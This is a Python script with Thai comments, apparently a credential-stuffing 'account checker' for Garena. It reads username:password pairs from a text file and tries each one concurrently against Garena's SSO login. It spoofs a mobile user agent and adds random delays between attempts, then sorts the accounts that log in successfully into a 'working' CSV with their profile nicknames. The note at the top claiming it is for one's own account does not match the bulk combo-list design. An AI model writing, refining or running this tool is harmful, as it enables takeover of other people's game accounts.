# LiteBot.py — เวอร์ชันเบาสำหรับ Termux (ใช้ httpx + bs4)
# ใช้กับ "บัญชีของคุณเอง" เท่านั้น
import asyncio, csv, os, time, random
from pathlib import Path
from typing import List, Tuple, Optional, Dict, Set
import httpx
from bs4 import BeautifulSoup
import yaml
from tqdm.asyncio import tqdm_asyncio

DEFAULT_CONF = {
    "login_url": "https://sso.garena.com/universal/login?locale=th",
    "profile_urls": ["https://account.garena.com/profile", "https://account.garena.com/"],
    "timeout_s": 20,
    "concurrency": 5,
    "pause_between": 0.5,
    "jitter_range": [0.1, 0.3],
    "user_agent": "Mozilla/5.0 (Linux; Android 12) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122 Mobile Safari/537.36",
    "resumable": True,
}

WORKING_CSV="results/working.csv"
FAILED_CSV="results/failed.csv"
LOG_FILE="logs/log.txt"

FAIL_WORDS=["invalid","incorrect","wrong","error","failed","try again","ไม่ถูกต้อง","ล้มเหลว","ผิดพลาด","ไม่สำเร็จ","กรอก"]

def log(msg:str):
    Path("logs").mkdir(parents=True, exist_ok=True)
    line=f"[{time.strftime('%Y-%m-%d %H:%M:%S')}] {msg}"
    print(line)
    with open(LOG_FILE,"a",encoding="utf-8") as f:f.write(line+"\n")

def wait_for_any_txt()->str:
    print("\n=== พิมพ์ชื่อไฟล์ .txt (เช่น accounts.txt) หรือ drag path มา ===")
    while True:
        path=input("ไฟล์: ").strip().strip('"').strip("'")
        if os.path.exists(path) and path.endswith(".txt"):
            return path
        print("❌ ไม่พบไฟล์ .txt ลองใหม่...")

def read_credentials(path:str)->List[Tuple[str,str]]:
    creds,seen=[],set()
    with open(path,"r",encoding="utf-8") as f:
        for line in f:
            s=line.strip()
            if not s or ":" not in s: continue
            u,p=s.split(":",1)
            k=f"{u}:{p}"
            if k in seen: continue
            seen.add(k);creds.append((u,p))
    return creds

async def try_login_and_get_nick(user,pwd,conf):
    async with httpx.AsyncClient(http2=True,headers={"User-Agent":conf["user_agent"]},
                                 timeout=conf["timeout_s"],follow_redirects=True) as client:
        r=await client.get(conf["login_url"])
        data={"username":user,"password":pwd,"remember":"on"}
        r2=await client.post(conf["login_url"],data=data)
        if any(w in r2.text.lower() for w in FAIL_WORDS):
            return None,"login_fail"
        for url in conf["profile_urls"]:
            rp=await client.get(url)
            soup=BeautifulSoup(rp.text,"html.parser")
            el=soup.select_one("[data-testid='display-name'],.profile-name,.user-name,.nickname,h1,h2")
            if el:
                val=el.get_text(" ",strip=True)
                if val: return val,"ok"
        return None,"no_nickname"

async def worker(sem,conf,user,pwd,results):
    async with sem:
        nick,reason=await try_login_and_get_nick(user,pwd,conf)
        results.append((user,nick,reason))
        await asyncio.sleep(conf["pause_between"]+random.uniform(*conf["jitter_range"]))

async def main():
    conf=DEFAULT_CONF
    Path("results").mkdir(parents=True,exist_ok=True)
    Path("logs").mkdir(parents=True,exist_ok=True)
    creds=read_credentials(wait_for_any_txt())
    sem=asyncio.Semaphore(conf["concurrency"])
    results=[]
    tasks=[asyncio.create_task(worker(sem,conf,u,p,results)) for u,p in creds]
    await tqdm_asyncio.gather(*tasks)
    with open(WORKING_CSV,"w",newline="",encoding="utf-8") as wf,\
         open(FAILED_CSV,"w",newline="",encoding="utf-8") as ff:
        w_ok=csv.writer(wf);w_ok.writerow(["username","nickname"])
        w_fail=csv.writer(ff);w_fail.writerow(["username","reason"])
        for u,nick,reason in results:
            if nick:w_ok.writerow([u,nick])
            else:w_fail.writerow([u,reason])
    log("done.")

if __name__=="__main__":
    asyncio.run(main())
